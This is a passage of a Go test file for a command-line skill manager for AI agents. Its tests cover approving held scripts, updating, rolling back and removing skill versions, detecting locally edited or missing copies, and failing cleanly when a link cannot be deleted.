	}
	s.ok("", "add", "example/pdf", "--yes", "--version", first[:16]) // run.sh is a script: held for review
	if code, _, errs := s.run("", "export", "pdf@sha256:"+first); code != 0 {
		t.Fatalf("export of the version held: exit %d, %q", code, errs)
	}
	// The Console's Install, as a later om writes it here.
	store := ".openmachine/skills/personal/"
	if err := os.MkdirAll(s.path(store+".versions/pdf"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Rename(s.path(store+".staged/"+first+"/pdf"), s.path(store+".versions/pdf/"+first)); err != nil {
		t.Fatal(err)
	}
	flags := []any{map[string]any{"rule": "script", "path": "run.sh", "line": 0}}
	s.entry("pdf", func(e map[string]any) {
		delete(e, "review")
		e["digest"] = "sha256:" + first
		e["approved"] = map[string]any{"via": "web", "by": "acct_1", "at": "2026-12-02T09:00:00Z", "flags": flags}
		e["versions"] = []any{map[string]any{"digest": "sha256:" + first, "at": "2026-12-02T09:00:00Z", "commit": commit, "flags": flags}}
	})
	s.ok("", "sync")
	if out := s.ok("", "list"); !strings.HasPrefix(out, "pdf  active  version "+first[:7]) {
		t.Fatalf("list printed:\n%s", out)
	}
	s.write(".agents/skills/pdf/run.sh", "echo edited\n")
	s.write(".agents/skills/pdf/notes.txt", "notes\n")
	second := skID("644", "SKILL.md", md, "644", "notes.txt", "notes\n", "755", "run.sh", "echo edited\n")
	if got := s.version(s.ok("", "update", "pdf")); got != second[:16] {
		t.Errorf("update read the edit as version %s; want %s", got, second[:16])
	}
}

// With the kept files of the version in use gone, its copy is taken as edited unless it is
// that version still: no other version is put over it, and update keeps it.
func TestSkillsEditedWithItsVersionGone(t *testing.T) {
	s := skHome(t)
	dir := s.skill("src/notes", "ref.md", "one\n")
	first := s.install(dir)
	s.write("src/notes/ref.md", "two\n")
	second := s.version(s.ok("", "update", "notes"))
	s.ok("", "update", "notes", "--yes", "--version", second)
	gone := func() {
		t.Helper()
		kept := ".openmachine/skills/personal/.versions/notes/" + strings.TrimPrefix(*s.lock().Skills["personal/notes"].Digest, "sha256:")
		if err := os.RemoveAll(s.path(kept)); err != nil || !s.exists(".openmachine/skills/personal/notes/SKILL.md") {
			t.Fatalf("%s is not removed, or the copy is missing: %v", kept, err)
		}
	}
	gone()
	// The copy as its version has it: an earlier version is put over it.
	if out := s.ok("", "list"); !strings.HasPrefix(out, "notes  active  version "+second[:7]+"  ") {
		t.Errorf("list printed:\n%s", out)
	}
	s.ok("", "rollback", "notes", "--yes", "--to", first[:7])
	gone()
	// An edit: neither rollback nor add puts another version over it.
	s.write(".agents/skills/notes/ref.md", "edited\n")
	edited := "notes was edited here. Keep the edit with /x/bin/om skills update notes, or drop it with /x/bin/om skills rollback notes --to " + first[:7] + "."
	s.refused(edited, "rollback", "notes", "--yes", "--to", second[:7])
	s.write("src/notes/ref.md", "three\n")
	s.refused(edited, "add", dir)
	if s.read(".agents/skills/notes/ref.md") != "edited\n" {
		t.Fatal("the edited copy was overwritten")
	}
	out := s.ok("", "update", "notes")
	if !strings.HasPrefix(out, "notes from the copy edited on this machine\n") {
		t.Fatalf("update printed:\n%s", out)
	}
	s.ok("", "update", "notes", "--yes", "--version", s.version(out))
	if out := s.ok("", "list"); !strings.HasPrefix(out, "notes  active  version ") || strings.Contains(out, "edited") || s.read(".agents/skills/notes/ref.md") != "edited\n" {
		t.Errorf("after the edit is kept list printed:\n%s", out)
	}
}

// A working copy that is gone is made again from its version, and is no edit: update,
// rollback and remove go on as with the copy there.
func TestSkillsCopyGone(t *testing.T) {
	s := skHome(t)
	dir := s.skill("src/pdf")
	first := s.install(dir)
	s.write("src/pdf/more.md", "two\n")
	s.install(dir)
	gone := func() {
		t.Helper()
		if err := os.RemoveAll(s.path(".openmachine/skills/personal/pdf")); err != nil {
			t.Fatal(err)
		}
	}
	gone()
	s.write("src/pdf/more.md", "three\n")
	out := s.ok("", "update", "pdf")
	gone()
	s.ok("", "update", "pdf", "--yes", "--version", s.version(out))
	if s.read(".agents/skills/pdf/more.md") != "three\n" {
		t.Errorf("update over a copy that is gone left:\n%s", s.read(".agents/skills/pdf/more.md"))
	}
	gone()
	if out := s.ok("", "rollback", "pdf", "--yes", "--to", first[:7]); !strings.HasSuffix(out, "rolled back pdf: "+skBoth+"\n") || s.exists(".agents/skills/pdf/more.md") {
		t.Errorf("rollback over a copy that is gone printed:\n%s", out)
	}
	gone()
	if out := s.ok("", "remove", "pdf"); strings.Contains(out, "edit") {
		t.Errorf("remove of a copy that is gone printed:\n%s", out)
	}
}

// A link that cannot be deleted leaves the skill in the lock, and nothing is said to be
// removed.
func TestSkillsRemoveLinkNotDeleted(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root writes any folder")
	}
	s := skHome(t)
	s.install(s.skill("src/pdf"))
	before := s.read(".openmachine/skills.lock")
	if err := os.Chmod(s.path(".claude/skills"), 0o555); err != nil {
		t.Fatal(err)
	}
	code, out, errs := s.run("", "remove", "pdf", "--yes")
	if code != 1 || strings.Contains(out, "removed") || errs != "om: Its link ~/.claude/skills/pdf cannot be deleted: permission denied.\n" {
		t.Errorf("remove: exit %d\n%s%s", code, out, errs)
	}
	if s.read(".openmachine/skills.lock") != before || !s.exists(".openmachine/skills/personal/pdf/SKILL.md") {
		t.Errorf("a remove that failed changed the lock:\n%s", s.read(".openmachine/skills.lock"))
	}
	if err := os.Chmod(s.path(".claude/skills"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out := s.ok("", "sync"); out != "pdf\n  ~/.agents/skills  linked\n  ~/.claude/skills  linked\n" {
		t.Errorf("sync printed:\n%s", out)
	}
	if out := s.ok("", "remove", "pdf", "--yes"); !strings.HasSuffix(out, "removed pdf from this machine\n") || len(s.links()) != 0 {
		t.Errorf("remove printed:\n%s", out)
	}
}
